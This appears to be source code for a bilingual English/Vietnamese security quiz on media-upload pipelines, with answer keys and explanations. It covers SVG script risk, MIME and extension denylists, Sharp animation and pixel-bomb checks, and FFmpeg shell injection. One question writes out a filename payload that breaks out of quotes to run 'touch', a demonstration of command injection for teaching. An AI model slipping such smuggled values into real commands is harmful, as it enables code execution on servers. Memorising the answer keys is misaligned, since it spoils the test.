            'The file is a valid SVG that renders a blue circle, its MIME really is <code>image/svg+xml</code>, its magic bytes really are XML, and Sharp reads it without complaint — measured above. Every content check tells the truth, and the truth is "this is a legitimate image". What makes it dangerous is a context you do not control: the attacker does not need your page at all, they send the victim the URL on your media domain, and a direct navigation runs the script with that origin. Two independent gates matter because the client supplies both the <code>Content-Type</code> header and the filename: an attacker who sends <code>image/png</code> with a file called <code>payload.svg</code> is caught by the extension, and one who sends a correct <code>image/svg+xml</code> named <code>innocent.png</code> is caught by the MIME. Reject if either fires; do not require them to agree. Option 1 is true about <code>&lt;img&gt;</code> and irrelevant. Option 3 gets the class backwards — the danger here is a file that is exactly what it claims. Option 4 invents a sanitizer; Sharp can <em>rasterize</em> the SVG to a script-free PNG (measured: the output PNG contains no "script" bytes), but that only helps if you store the raster and destroy the original.',
            'File này là một SVG hợp lệ vẽ ra một hình tròn xanh, MIME của nó đúng là <code>image/svg+xml</code>, magic byte của nó đúng là XML, và Sharp đọc nó không kêu ca gì — đã đo ở trên. Mọi phép kiểm nội dung đều nói thật, và sự thật là "đây là một tấm ảnh hợp lệ". Cái làm nó nguy hiểm là một ngữ cảnh bạn không kiểm soát: kẻ tấn công chẳng cần trang của bạn, họ gửi nạn nhân cái URL nằm trên tên miền media của bạn, và một lượt điều hướng trực tiếp sẽ chạy script với đúng origin đó. Hai cổng độc lập là quan trọng vì client cung cấp cả header <code>Content-Type</code> lẫn tên file: kẻ gửi <code>image/png</code> với một file tên <code>payload.svg</code> bị đuôi file bắt, còn kẻ gửi <code>image/svg+xml</code> đúng chuẩn với tên <code>innocent.png</code> thì bị MIME bắt. Từ chối nếu MỘT trong hai nổ; đừng bắt chúng phải đồng ý với nhau. Phương án 1 nói đúng về <code>&lt;img&gt;</code> và không liên quan. Phương án 3 lộn ngược lớp vấn đề — nguy hiểm ở đây là một file đúng y như nó khai. Phương án 4 bịa ra một bộ làm sạch; Sharp có thể RASTER HOÁ cái SVG thành một PNG không còn script (đo thật: PNG xuất ra không chứa byte "script" nào), nhưng điều đó chỉ giúp được nếu bạn lưu bản raster và huỷ bản gốc.',
          ),
        }),

        // q13 · đáp án 3
        mcq({
          prompt: B(
            'A guard rejects an upload when <code>DANGEROUS_MIME.has(mime) || DANGEROUS_EXT.test(name)</code>. A reviewer proposes tightening it to <code>&amp;&amp;</code> "so we only reject files where both signals agree, and stop rejecting legitimate photos from mobile Safari". What is wrong with that?',
            'Một chốt chặn loại một bản upload khi <code>DANGEROUS_MIME.has(mime) || DANGEROUS_EXT.test(name)</code>. Một người review đề xuất siết lại thành <code>&amp;&amp;</code> "để chỉ loại những file mà cả hai tín hiệu đều đồng ý, và thôi loại nhầm ảnh thật từ Safari di động". Đề xuất đó sai ở đâu?',
          ),
          options: [
            B(
              'Nothing is wrong with <code>&amp;&amp;</code>; the real flaw is using denylists at all. Switching to a single MIME allowlist containing <code>image/jpeg</code>, <code>image/png</code>, <code>image/webp</code>, and <code>application/octet-stream</code> fixes mobile Safari and makes the operator irrelevant.',
              'Toán tử <code>&amp;&amp;</code> không sai; vấn đề thật là việc dùng danh sách cấm. Chuyển sang một danh sách MIME cho phép gồm <code>image/jpeg</code>, <code>image/png</code>, <code>image/webp</code> và <code>application/octet-stream</code> sẽ sửa xong Safari di động và khiến toán tử thành thừa.',
            ),
            B(
              'The change is safe and faster: <code>&amp;&amp;</code> short-circuits on the cheap <code>Set</code> lookup so the regex runs rarely, letting mobile Safari uploads pass without weakening security.',
              'Thay đổi đó vừa an toàn vừa nhanh hơn: <code>&amp;&amp;</code> đoản mạch ở phép tra <code>Set</code> rẻ nên regex chạy rất ít, cho ảnh Safari di động đi qua mà không yếu bảo mật.',
            ),
            B(
              'Changing to <code>&amp;&amp;</code> only alters the per-bucket family check that separates images from audio; the dangerous-file block runs earlier in middleware before any bucket is resolved, so this edit cannot weaken SVG or HTML blocking.',
              'Đổi sang <code>&amp;&amp;</code> chỉ tác động tới phép kiểm họ file theo bucket để tách ảnh khỏi âm thanh; khối chặn file nguy hiểm vốn chạy sớm hơn ở middleware trước khi xác định bucket, nên lần sửa này không làm yếu việc chặn SVG hay HTML.',
            ),
            B(
              'Client controls both signals, so <code>&amp;&amp;</code> lets a spoofed MIME + <code>.svg</code> slip past. Keep <code>||</code> unconditional, and fix mobile Safari separately by skipping the family check on empty or <code>application/octet-stream</code>.',
              'Client gửi cả hai tín hiệu nên <code>&amp;&amp;</code> để lọt file giả một vế (như <code>image/png</code> kèm <code>.svg</code>). Giữ <code>||</code> vô điều kiện, còn Safari di động xử lý riêng bằng cách bỏ kiểm họ khi MIME rỗng hay <code>application/octet-stream</code>.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'The whole point of two gates is that each one alone is client-controlled. A browser sends whatever <code>Content-Type</code> it likes in the multipart part header, and the filename comes verbatim from <code>Content-Disposition</code>. With <code>||</code>, an attacker must make <em>both</em> look innocent — and a file that is neither named <code>.svg</code> nor typed <code>image/svg+xml</code> is one the browser will not treat as SVG on navigation either. With <code>&amp;&amp;</code>, one honest-looking half is enough. The reviewer\'s motivation is a genuine problem: drag-and-drop from some mobile browsers sends an empty or <code>application/octet-stream</code> type, and a strict family check rejects real photos. The repo resolves that separately — skip the family check for unknown MIME, keep the dangerous check unconditional, and derive the stored <code>Content-Type</code> from the extension so an octet-stream upload is never served back as HTML. Option 1 is appealing but an allowlist of image MIME types still admits <code>image/svg+xml</code> unless you remember to exclude it, and it does not address the filename half at all. Option 2 optimises the wrong thing and quietly accepts the hole. Option 3 mislocates the change.',
            'Toàn bộ ý nghĩa của hai cổng là mỗi cổng đứng một mình đều do client điều khiển. Trình duyệt gửi <code>Content-Type</code> nào tuỳ nó trong header của phần multipart, còn tên file thì tới nguyên văn từ <code>Content-Disposition</code>. Với <code>||</code>, kẻ tấn công phải làm CẢ HAI trông vô hại — mà một file không tên <code>.svg</code> lẫn không mang loại <code>image/svg+xml</code> thì trình duyệt cũng sẽ không coi nó là SVG lúc điều hướng. Với <code>&amp;&amp;</code>, chỉ cần một nửa trông lương thiện là đủ. Động cơ của người review là một vấn đề có thật: kéo-thả từ một số trình duyệt di động gửi loại rỗng hoặc <code>application/octet-stream</code>, và một phép kiểm họ nghiêm ngặt sẽ loại nhầm ảnh thật. Kho giải chuyện đó riêng — bỏ qua phép kiểm họ khi MIME không rõ, giữ phép kiểm nguy hiểm là vô điều kiện, và suy <code>Content-Type</code> lưu trữ từ đuôi file để một bản upload octet-stream không bao giờ được phục vụ lại dưới dạng HTML. Phương án 1 nghe hấp dẫn nhưng một danh sách cho phép các MIME ảnh vẫn nhận <code>image/svg+xml</code> nếu bạn quên loại nó ra, và nó không đụng gì tới nửa tên file. Phương án 2 tối ưu nhầm thứ và âm thầm chấp nhận cái lỗ. Phương án 3 đặt sai vị trí của thay đổi.',
          ),
        }),

        // q14 · đáp án 1
        mcq({
          prompt: B(
            'Users report that uploaded GIFs "become still images". No exception, no log line. The pipeline was measured on a 48-frame GIF:' +
              code("GIF nguồn: gif 480x270 pages=48 loop=0 delay[0]=40 bytes=293569\nMẶC ĐỊNH      → webp pages=undefined  3786 B\nanimated:true → webp pages=48       41674 B  (96 ms)") +
              'What happened, and where does the option belong?',
            'Người dùng báo GIF upload lên "thành ảnh tĩnh". Không exception, không dòng log nào. Pipeline được đo trên một GIF 48 frame:' +
              code("GIF nguồn: gif 480x270 pages=48 loop=0 delay[0]=40 bytes=293569\nMẶC ĐỊNH      → webp pages=undefined  3786 B\nanimated:true → webp pages=48       41674 B  (96 ms)") +
              'Chuyện gì đã xảy ra, và tuỳ chọn đó thuộc về đâu?',
          ),
          options: [
            B(
              'The WebP encoder dropped the remaining frames because no per-frame <code>delay</code> array was provided, leaving it with no frame timing so it fell back to a single keyframe; passing <code>delay: meta.delay</code> to <code>.webp()</code> restores all 48.',
              'Bộ encode WebP bỏ các frame còn lại vì không nhận được mảng <code>delay</code> cho từng frame, nên không có nhịp thời gian để ghi và lùi về một keyframe duy nhất; truyền <code>delay: meta.delay</code> vào <code>.webp()</code> sẽ giữ đủ 48 frame.',
            ),
            B(
              'Sharp loads only frame 0 by default unless <code>{ animated: true }</code> is passed to the <code>sharp()</code> constructor — not <code>.webp()</code>. It fails silently, so check <code>metadata().pages</code> before encoding to detect animated inputs.',
              'Sharp mặc định chỉ nạp frame 0 trừ khi truyền <code>{ animated: true }</code> vào constructor <code>sharp()</code> — không phải <code>.webp()</code>. Lỗi này xảy ra âm thầm, nên hãy kiểm <code>metadata().pages</code> trước khi encode.',
            ),
            B(
              'Counting all 48 frames exceeded Sharp\'s default <code>limitInputPixels</code>, so libvips silently truncated the load to frame 0; raising the pixel limit restores animation.',
              'Tính đủ 48 frame làm GIF vượt <code>limitInputPixels</code> mặc định nên libvips âm thầm cắt lượt nạp xuống còn frame 0; nâng giới hạn pixel lên sẽ khôi phục ảnh động.',
            ),
            B(
              'Standard WebP supports only still images, so converting a GIF to WebP collapses it to one frame by design; the 41,674-byte output in the second row is a Sharp-specific multi-page sequence format that browsers cannot play directly.',
              'WebP tiêu chuẩn chỉ hỗ trợ ảnh tĩnh nên chuyển GIF sang WebP tất yếu gộp về một frame; kết quả 41.674 byte ở dòng thứ hai là định dạng chuỗi nhiều trang riêng của Sharp mà trình duyệt không thể tự phát trực tiếp.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'This is the quietest failure in the library. The default pipeline loads page 0 and encodes it; nothing throws, nothing warns, and the output is a perfectly valid single-frame WebP — 3,786 bytes where the animated version is 41,674. The option is a <em>load</em> option, so it belongs on the constructor: by the time <code>.webp()</code> runs there is only one frame in the pipeline to encode, which is why putting it there does nothing. The guard is one header read you are already doing: <code>metadata().pages</code> reported 48 before any encode. Two details worth carrying: on sharp 0.35.4 a still WebP reports <code>pages: undefined</code> rather than <code>1</code>, so test for <code>(pages ?? 1) &gt; 1</code>; and the source <code>loop</code> and <code>delay</code> are worth passing through to <code>.webp()</code> so a GIF authored to play twice does not become an infinite loop. Option 1 confuses preserving timing with preserving frames. Option 3 describes a limit that does apply to animated loads (see the next question) but would have raised <code>Input image exceeds pixel limit</code>, not silently truncated. Option 4 is false — animated WebP is a standard container that every current browser plays.',
            'Đây là kiểu hỏng câm lặng nhất của thư viện. Pipeline mặc định nạp trang 0 rồi encode nó; không gì ném lỗi, không gì cảnh báo, và output là một WebP một frame hoàn toàn hợp lệ — 3.786 byte trong khi bản động là 41.674. Đó là một tuỳ chọn LÚC NẠP, nên nó thuộc về constructor: tới lúc <code>.webp()</code> chạy thì trong pipeline chỉ còn đúng một frame để encode, và đó là lý do đặt nó ở đấy chẳng làm được gì. Chốt chặn là một lượt đọc header mà bạn vốn đã làm: <code>metadata().pages</code> đã báo 48 trước mọi lượt encode. Hai chi tiết đáng mang theo: trên sharp 0.35.4 một WebP tĩnh báo <code>pages: undefined</code> chứ không phải <code>1</code>, nên hãy kiểm <code>(pages ?? 1) &gt; 1</code>; và <code>loop</code> cùng <code>delay</code> của nguồn đáng được truyền tiếp vào <code>.webp()</code> để một GIF được soạn để phát hai lần không biến thành vòng lặp vô hạn. Phương án 1 lẫn việc giữ NHỊP với việc giữ FRAME. Phương án 3 mô tả một giới hạn có áp dụng cho lượt nạp ảnh động (xem câu kế) nhưng nó sẽ ném <code>Input image exceeds pixel limit</code> chứ không cắt cụt trong im lặng. Phương án 4 sai — WebP động là một container tiêu chuẩn mà mọi trình duyệt hiện nay đều phát được.',
          ),
        }),

        // q15 · đáp án 0
        mcq({
          prompt: B(
            'The same 480×270, 48-frame GIF was loaded twice with a deliberately tiny budget:' +
              code("w*h = 129600 px, w*h*pages = 6220800 px\n\nlimitInputPixels=200_000 với animated:true → \"Input image exceeds pixel limit\"\nlimitInputPixels=200_000 KHÔNG animated   → KHÔNG lỗi") +
              'What does this tell you about a pixel budget in a product that accepts animation?',
            'Cùng một GIF 480×270, 48 frame được nạp hai lần với một ngân sách cố ý đặt thật nhỏ:' +
              code("w*h = 129600 px, w*h*pages = 6220800 px\n\nlimitInputPixels=200_000 với animated:true → \"Input image exceeds pixel limit\"\nlimitInputPixels=200_000 KHÔNG animated   → KHÔNG lỗi") +
              'Điều này nói gì về một ngân sách pixel trong sản phẩm có nhận ảnh động?',
          ),
          options: [
            B(
              'libvips counts every loaded page against <code>limitInputPixels</code>, but <code>metadata().width × height</code> measures only one frame (129,600 here). Your header check must multiply by <code>(pages ?? 1)</code> so multi-frame GIF bombs cannot slip through.',
              'libvips tính mọi trang được nạp vào <code>limitInputPixels</code>, nhưng <code>metadata().width × height</code> chỉ đo một frame (129.600 ở đây). Phép kiểm header của bạn phải nhân thêm <code>(pages ?? 1)</code> để bom GIF nhiều frame không lọt qua.',
            ),
            B(
              '<code>limitInputPixels</code> is unreliable for animations and should stay default; use a frame-count cap instead, since GIF frame dimensions cannot be read until every page decodes.',
              '<code>limitInputPixels</code> không đáng tin với ảnh động và nên để mặc định; hãy dùng trần số frame thay thế vì kích thước từng khung GIF chưa đọc được trước khi giải mã hết.',
            ),
            B(
              'The pixel limit applies to the encoded output rather than the input — one 480×270 frame encodes below 200,000 pixels while 48 frames exceed it — so you should enforce your budget against the target output dimensions instead of the input header.',
              'Giới hạn pixel áp lên output đã encode chứ không phải input — một frame 480×270 encode nằm dưới 200.000 pixel còn 48 frame thì vượt — nên bạn cần đặt ngân sách theo kích thước đầu ra dự kiến thay vì kiểm header đầu vào.',
            ),
            B(
              'Animated loads bypass Sharp\'s built-in default pixel limit completely and only respect an explicitly passed number, so any service accepting GIFs must pass <code>limitInputPixels</code> manually even when the default ceiling would already be low enough.',
              'Lượt nạp ảnh động bỏ qua hoàn toàn giới hạn pixel mặc định của Sharp và chỉ tuân theo con số truyền tường minh, nên mọi dịch vụ nhận GIF đều bắt buộc truyền <code>limitInputPixels</code> kể cả khi trần mặc định vốn đã đủ thấp.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'Two layers, and only one of them knows about frames. The constructor option is enforced by libvips against what it actually loads: with <code>animated: true</code> that is 480 × 270 × 48 = 6,220,800 pixels, which blows a 200,000-pixel budget; without it, 129,600 pixels, which does not. Your own explicit check reads <code>metadata()</code>, and there <code>width</code> and <code>height</code> describe one frame — 129,600 either way. So the header check has to multiply by <code>pages</code> itself, otherwise it passes exactly the input the option would reject. The attack this closes is Chapter 1\'s bomb on a different axis: 1000×1000 is 1 MP and unremarkable, but 2,000 flat-colour frames of it is 2,000 MP in a file that compresses to a few hundred kilobytes. Option 2 is wrong on both halves — the measurement shows the option working, and <code>pages</code> comes from the header, not from a decode. Option 3 has the direction backwards; the limit is on input pixels, which is the whole point, since the output is small precisely when the input was pathological. Option 4 invents an exemption that the measurement contradicts.',
            'Hai lớp, và chỉ một lớp biết tới số frame. Tuỳ chọn ở constructor được libvips thi hành trên đúng thứ nó NẠP: với <code>animated: true</code> thì đó là 480 × 270 × 48 = 6.220.800 pixel, thổi bay một ngân sách 200.000 pixel; không có nó thì là 129.600 pixel, và không sao cả. Phép kiểm tường minh của bạn thì đọc <code>metadata()</code>, mà ở đó <code>width</code> và <code>height</code> mô tả MỘT frame — 129.600 ở cả hai trường hợp. Nên phép kiểm header phải tự nhân với <code>pages</code>, không thì nó cho qua đúng cái đầu vào mà tuỳ chọn kia sẽ từ chối. Đòn tấn công mà điều này bịt lại chính là quả bom của Chương 1 trên một trục khác: 1000×1000 là 1 MP, chẳng có gì đáng nói, nhưng 2.000 frame một màu của nó là 2.000 MP trong một file nén còn vài trăm kilobyte. Phương án 2 sai ở cả hai nửa — phép đo cho thấy tuỳ chọn đó hoạt động, và <code>pages</code> đến từ header chứ không từ một lượt giải mã. Phương án 3 lộn chiều; giới hạn đặt trên PIXEL ĐẦU VÀO, và đó chính là điểm mấu chốt, vì output nhỏ đúng vào lúc input bệnh hoạn nhất. Phương án 4 bịa ra một sự miễn trừ mà phép đo bác bỏ.',
          ),
        }),

        // q16 · đáp án 2
        mcq({
          prompt: B(
            'A pipeline converts a 48-frame animated GIF (480×270) to animated WebP with <code>sharp(buf, { animated: true }).resize({ width: 240 }).webp().toBuffer({ resolveWithObject: true })</code>, then stores <code>info.width</code> and <code>info.height</code> in the database as the image\'s display size. In the UI, the animated WebP renders inside a tall, narrow 240×6480 box. Why did that happen, and what fixes it?',
            'Một pipeline chuyển ảnh GIF động 48 frame (480×270) sang WebP động bằng <code>sharp(buf, { animated: true }).resize({ width: 240 }).webp().toBuffer({ resolveWithObject: true })</code>, rồi lưu <code>info.width</code> và <code>info.height</code> vào cơ sở dữ liệu làm kích thước hiển thị. Trên giao diện, ảnh WebP động bị đặt trong khung cao và hẹp 240×6480. Vì sao chuyện này xảy ra, và cách sửa là gì?',
          ),
          options: [
            B(
              'Passing only <code>width</code> caused Sharp to multiply height by the frame count instead of preserving aspect ratio; passing both <code>width: 240</code> and <code>height: 135</code> with <code>fit: \'fill\'</code> stops <code>info.height</code> from multiplying.',
              'Chỉ truyền <code>width</code> làm Sharp nhân chiều cao theo số frame thay vì giữ tỉ lệ khung hình; truyền cả <code>width: 240</code> lẫn <code>height: 135</code> kèm <code>fit: \'fill\'</code> sẽ ngăn <code>info.height</code> bị nhân lên.',
            ),
            B(
              'Animated WebP does not store per-frame dimensions in its header, so Sharp reports the raw decoded buffer stride as <code>info.height</code>; probing the output with <code>ffprobe</code> is the only reliable way to read single-frame height.',
              'WebP động không lưu kích thước từng frame trong header nên Sharp báo stride của bộ đệm giải mã làm <code>info.height</code>; chạy <code>ffprobe</code> lên file đầu ra là cách đáng tin duy nhất để đọc chiều cao một frame.',
            ),
            B(
              'libvips stacks animated frames into one vertical strip (48 × 135 = 6480), so <code>info.height</code> is the total strip height. Read output <code>metadata()</code> and store <code>pageHeight ?? height</code> for one frame\'s height.',
              'libvips xếp các frame động thành một dải dọc (48 × 135 = 6480), nên <code>info.height</code> là chiều cao cả dải. Hãy đọc <code>metadata()</code> của output và lưu <code>pageHeight ?? height</code> làm chiều cao một frame.',
            ),
            B(
              '<code>{ animated: true }</code> exported a vertical CSS sprite sheet rather than an animated WebP, which browsers display as one 240×6480 column; omit <code>{ animated: true }</code> so Sharp emits a normal 240×135 animation.',
              '<code>{ animated: true }</code> đã xuất ra một sprite sheet dọc thay vì WebP động nên trình duyệt hiện thành một cột 240×6480; hãy bỏ <code>{ animated: true }</code> để Sharp xuất ra ảnh động 240×135 bình thường.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'When an animated image is loaded with <code>{ animated: true }</code>, libvips represents all frames stacked vertically in a single tall strip — here 48 frames scaled proportionally from 480×270 to 240×135 form a 240×6480 image with <code>pageHeight = 135</code>. The encoded WebP file is a normal 240×135 animation, but <code>toBuffer({ resolveWithObject: true })</code> reports the pipeline image\'s total dimensions in <code>info.height</code> (6480). Storing <code>info.height</code> straight into the UI aspect-ratio column stretches the container to 240×6480. Re-reading the output buffer with <code>metadata()</code> and saving <code>pageHeight ?? height</code> returns the true single-frame height (135) for animated outputs and still works cleanly for static images where <code>pageHeight</code> is undefined — and stays accurate even if the WebP encoder merges identical consecutive frames and changes <code>pages</code>. Keep animated resizes aspect-preserving (width-only or <code>fit: \'inside\'</code>) unless you intend default <code>fit: \'cover\'</code> to crop each frame. Option 1 is wrong because passing both axes still produces a 48-frame vertical strip with <code>info.height = 6480</code>. Option 2 is wrong because animated WebP stores canvas dimensions in its header and Sharp\'s <code>metadata()</code> reads them directly. Option 4 confuses libvips\'s internal strip with the WebP output; removing <code>{ animated: true }</code> drops frames 1–47 and produces a still image.',
            'Khi ảnh động được nạp với <code>{ animated: true }</code>, libvips biểu diễn toàn bộ các frame xếp chồng theo chiều dọc thành một dải ảnh cao — ở đây 48 frame thu nhỏ theo đúng tỉ lệ từ 480×270 xuống 240×135 tạo thành dải 240×6480 với <code>pageHeight = 135</code>. File WebP xuất ra vẫn là ảnh động 240×135 bình thường, nhưng <code>toBuffer({ resolveWithObject: true })</code> báo tổng kích thước của ảnh trong pipeline qua <code>info.height</code> (6480). Lưu thẳng <code>info.height</code> vào cột tỉ lệ hiển thị sẽ kéo khung UI thành 240×6480. Đọc lại buffer đầu ra bằng <code>metadata()</code> rồi lưu <code>pageHeight ?? height</code> sẽ lấy đúng chiều cao một frame (135) cho ảnh động và vẫn dùng chung gọn gàng cho ảnh tĩnh (nơi <code>pageHeight</code> là undefined) — đồng thời vẫn chính xác kể cả khi bộ encode WebP gộp các frame liên tiếp giống nhau làm đổi <code>pages</code>. Cũng nên giữ resize ảnh động theo tỉ lệ gốc (chỉ truyền <code>width</code> hoặc dùng <code>fit: \'inside\'</code>) trừ khi bạn cố ý muốn <code>fit: \'cover\'</code> mặc định cắt từng frame. Phương án 1 sai vì truyền cả hai chiều vẫn cho dải dọc 48 frame có <code>info.height = 6480</code>. Phương án 2 sai vì WebP động lưu sẵn kích thước khung hình trong header và <code>metadata()</code> của Sharp đọc được trực tiếp. Phương án 4 nhầm dải nội bộ của libvips với file WebP xuất ra; bỏ <code>{ animated: true }</code> sẽ mất frame 1–47 và biến ảnh thành ảnh tĩnh.',
          ),
        }),

        // q17 · đáp án 1
        mcq({
          prompt: B(
            'A team switches a pipeline from WebP to AVIF, keeping the quality number. Measured on the same 4032×3024 source resized to 1200 px wide:' +
              code("webp q=80 →  264 KB   193 ms\navif q=80 →  527 KB   841 ms\navif q=65 →  310 KB   754 ms\navif q=50 →  166 KB   623 ms\navif q=45 →  134 KB   607 ms") +
              'Why did the files double, and what is the correct response?',
            'Một nhóm chuyển pipeline từ WebP sang AVIF và giữ nguyên con số quality. Đo trên cùng nguồn 4032×3024 thu về rộng 1200 px:' +
              code("webp q=80 →  264 KB   193 ms\navif q=80 →  527 KB   841 ms\navif q=65 →  310 KB   754 ms\navif q=50 →  166 KB   623 ms\navif q=45 →  134 KB   607 ms") +
              'Vì sao file to gấp đôi, và phản ứng đúng là gì?',
          ),
          options: [
            B(
              'AVIF encodes an auxiliary alpha plane by default even on opaque JPEGs, so photographs pay for an unused channel; passing <code>alphaQuality: 0</code> removes that overhead and brings AVIF q=80 down near WebP\'s 264 KB.',
              'AVIF mặc định mã hoá thêm một mặt phẳng alpha ngay cả với ảnh JPEG đục, nên ảnh chụp phải trả thêm dung lượng cho kênh không dùng; truyền <code>alphaQuality: 0</code> sẽ bỏ phần dư này và đưa AVIF q=80 về gần 264 KB của WebP.',
            ),
            B(
              'WebP and AVIF quality numbers are unrelated scales: AVIF q=80 targets much higher fidelity than WebP q=80 (527 KB vs 264 KB), while AVIF around q=50 lands at 166 KB. Re-tune quality and verify visual quality whenever you switch formats.',
              'Số quality của WebP và AVIF thuộc hai thang khác nhau: AVIF q=80 nhắm độ trung thực cao hơn hẳn WebP q=80 (527 KB so với 264 KB), còn quanh AVIF q=50 chỉ 166 KB. Cần chỉnh lại quality và kiểm mắt khi đổi định dạng.',
            ),
            B(
              'Sharp defaults AVIF to its fastest effort preset, which skips deep block-prediction searches and leaves redundancy in the file; the 527 KB bloat is an effort setting issue rather than a quality-scale mismatch, so raising effort solves it.',
              'Sharp mặc định chạy AVIF ở mức effort nhanh nhất nên bỏ qua bước tìm dự đoán khối sâu và để lại nhiều dư thừa; mức phình 527 KB là do cài đặt effort chứ không phải lệch thang quality, nên tăng effort lên sẽ giải quyết được.',
            ),
            B(
              'AVIF is built primarily for flat illustrations and UI screenshots rather than natural photographs, where its intra-block prediction works best; doubling in size on a photo is expected behavior, so the fix is to keep WebP for photos.',
              'AVIF vốn được thiết kế chủ yếu cho đồ hoạ phẳng và ảnh chụp màn hình thay vì ảnh chụp tự nhiên, nơi phép dự đoán trong khối phát huy tốt nhất; file ảnh chụp tăng gấp đôi là bình thường, nên cách xử lý là giữ WebP cho ảnh chụp.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'The number 80 means one thing to <code>libwebp</code> and a different thing to <code>libaom</code>; they share a 1–100 range and nothing else. Carried across unchanged it produces a file twice the size at a quality nobody can see, which is the worst of both trades. Re-tuned to the perceptual equivalent it produces the win AVIF is supposed to deliver: 166 KB against 264 KB, 37% smaller. Note also what the timing column does <em>not</em> support: on this build (libaom 3.15.0, darwin-arm64) AVIF q=50 took 623 ms against WebP\'s 193 ms, a factor of 3.2 — the course text says 10–13×, which does not reproduce here, so the speed argument for keeping WebP on an upload path is weaker on this hardware than the lesson implies. The quality-scale trap reproduces exactly; the speed ratio does not. Option 1 invents an alpha cost. Option 3 is measurably wrong in this table: effort is unchanged across all five rows, and the size varies by a factor of four purely from quality. Option 4 contradicts the last two rows, where AVIF beats WebP comfortably on the same photograph.',
            'Con số 80 nghĩa là một thứ với <code>libwebp</code> và một thứ khác với <code>libaom</code>; chúng dùng chung khoảng 1–100 và không chung gì khác. Mang qua nguyên xi thì nó sinh ra một file to gấp đôi ở mức chất lượng không ai thấy được, tức là tệ ở cả hai vế đánh đổi. Tinh chỉnh lại về mức tương đương cảm nhận thì nó cho đúng phần lợi mà AVIF đáng ra phải mang lại: 166 KB so với 264 KB, nhỏ hơn 37%. Cũng hãy để ý điều mà cột thời gian KHÔNG ủng hộ: trên bản dựng này (libaom 3.15.0, darwin-arm64), AVIF q=50 mất 623 ms so với 193 ms của WebP, tức 3,2 lần — lời văn giáo trình nói 10–13 lần, và điều đó không tái hiện được ở đây, nên lập luận về tốc độ để giữ WebP trên đường upload yếu hơn trên phần cứng này so với những gì bài học ngụ ý. Cái bẫy thang quality thì tái hiện chính xác; tỉ số tốc độ thì không. Phương án 1 bịa ra một khoản chi phí alpha. Phương án 3 sai một cách đo được ngay trong bảng này: effort không đổi qua cả năm dòng, và kích thước biến thiên gấp bốn lần thuần tuý do quality. Phương án 4 mâu thuẫn với hai dòng cuối, nơi AVIF thắng WebP thoải mái trên đúng tấm ảnh đó.',
          ),
        }),

        /* ── Chương 3 — FFmpeg từ Node (7 câu) ────────────────────────────── */

        // q18 · đáp án 0
        mcq({
          prompt: B(
            'A thumbnail service builds its command as a string and runs it through <code>exec()</code>. The input path is in double quotes, "so filenames with spaces are safe". A file was uploaded with this name, and the shell string was run for real:' +
              code("CHUỖI: ffmpeg -y -ss 00:00:01 -i \"/tmp/video-thumb-input-1.mp4\";touch INJECTION_PROOF;#\" -vframes 1 \"/tmp/out.jpg\"\nfile INJECTION_PROOF tồn tại? true") +
              'What is the fix, and why is it not "escape the filename better"?',
            'Một dịch vụ thumbnail dựng lệnh của nó thành một chuỗi rồi chạy qua <code>exec()</code>. Đường dẫn đầu vào nằm trong nháy kép, "cho an toàn với tên file có dấu cách". Một file được upload lên với cái tên này, và chuỗi shell đã được chạy thật:' +
              code("CHUỖI: ffmpeg -y -ss 00:00:01 -i \"/tmp/video-thumb-input-1.mp4\";touch INJECTION_PROOF;#\" -vframes 1 \"/tmp/out.jpg\"\nfile INJECTION_PROOF tồn tại? true") +
              'Cách vá là gì, và vì sao không phải là "escape tên file kỹ hơn"?',
          ),
          options: [
            B(
              'Pass an argv array to <code>execFile</code> or <code>spawn</code> so no shell runs at all: each element is one literal argument with no quote or metacharacter parsing. Escaping is an error-prone denylist, whereas removing the shell eliminates the whole injection surface.',
              'Truyền mảng argv cho <code>execFile</code>/<code>spawn</code> để không có shell nào chạy: mỗi phần tử là một tham số nguyên văn, không phân giải nháy hay ký tự đặc biệt. Escape chỉ là danh sách cấm dễ sót, còn bỏ hẳn shell triệt tiêu cả bề mặt tấn công.',
            ),
            B(
              'Switch the double quotes around the input path to single quotes. Because a POSIX shell disables variable expansion and metacharacter interpretation inside single quotes, the semicolon and comment symbol lose their meaning and stay part of the filename.',
              'Đổi cặp nháy kép bọc đường dẫn đầu vào sang nháy đơn. Vì shell POSIX tắt hoàn toàn việc khai triển biến và diễn giải ký tự đặc biệt bên trong nháy đơn, dấu chấm phẩy và dấu thăng sẽ mất tác dụng và chỉ còn là một phần của tên file.',
            ),
            B(
              'Keep <code>exec()</code> with <code>{ shell: \'/bin/sh\', timeout: 60000 }</code> and require a <code>video/*</code> MIME type before spawning. Upload validation is where hostile filenames belong, and the timeout caps the impact of anything that slips past.',
              'Giữ <code>exec()</code> kèm <code>{ shell: \'/bin/sh\', timeout: 60000 }</code> và bắt buộc MIME type là <code>video/*</code> trước khi chạy. Cổng upload mới là chỗ chặn tên file độc hại, còn timeout sẽ giới hạn thiệt hại của bất kỳ payload nào lọt qua.',
            ),
            B(
              'Call <code>path.normalize()</code> on the path before interpolating it into the command string. Normalization collapses the injected segment into a single valid path token, after which the shell treats it as one word and ignores the semicolon.',
              'Gọi <code>path.normalize()</code> lên đường dẫn trước khi ghép vào chuỗi lệnh. Phép chuẩn hoá gộp đoạn bị chèn thành một token đường dẫn hợp lệ duy nhất, sau đó shell coi nó là một từ đơn và bỏ qua dấu chấm phẩy bên trong.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'The quotes look like the defence and they are the vulnerability. The attacker supplies a quote of their own: their <code>"</code> closes the quoted argument, their <code>;</code> ends the command, and their <code>#</code> comments out the rest of the line. Reproduced here end to end — the <code>touch</code> ran and the file appeared, as the Node process user, with that process\'s environment. The same filename passed to <code>execFileSync</code> as an argv element produced only <code>Error opening input file</code>, which is the correct outcome: a filename containing <code>;</code> is just a filename containing <code>;</code>, and no such file exists. Option 2 is a common belief and false in the general case: single quotes are themselves closable by a single quote in the payload, and you are back where you started. Option 3 keeps the shell and leans on gates that were never designed to sanitize for one — the repo\'s <code>DANGEROUS_EXT</code> regex is <code>$</code>-anchored and this payload ends in <code>#</code>, while the family check only wants a <code>video/*</code> MIME the attacker sets themselves. A timeout bounds a hang, not an exploit. Option 4 misunderstands <code>normalize</code>, which is string arithmetic on separators and has no opinion about shell syntax.',
